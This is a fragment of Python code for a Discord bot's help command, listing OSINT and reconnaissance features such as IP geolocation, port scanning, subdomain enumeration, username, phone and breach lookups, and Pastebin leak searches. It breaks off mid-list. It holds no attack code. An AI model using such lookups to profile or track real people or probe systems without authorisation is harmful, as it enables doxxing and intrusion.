async def help_command(interaction: discord.Interaction) -> None:
    commands = [
        ("ipinfo", "IP location, ISP, and proxy information"),
        ("geoip", "Coordinates, city, country, and timezone"),
        ("asn", "ASN and network information"),
        ("reverseip", "Find domains hosted on an IP"),
        ("portscan", "Check a small set of authorized common ports"),
        ("whois", "Domain WHOIS lookup"),
        ("domainip", "Resolve a domain to IP addresses"),
        ("dnsrecords", "A, MX, TXT, NS, and CNAME records"),
        ("sslinfo", "SSL certificate details"),
        ("headers", "HTTP response headers"),
        ("subdomains", "Enumerate publicly visible subdomains"),
        ("usernamesearch", "Check username availability across platforms"),
        ("phonelookup", "Carrier and number-type lookup"),
        ("emailcheck", "Check HIBP breach results"),
        ("pastebin", "Search Pastebin for public leaks"),
        ("sociallinks", "Build social-media profile URLs"),
        ("userinfo", "Discord user information"),
        ("serverinfo", "Discord server information"),
Use Control + Shift + m to toggle the tab key moving focus. Alternatively, use esc then tab to move to the next interactive element on the page.
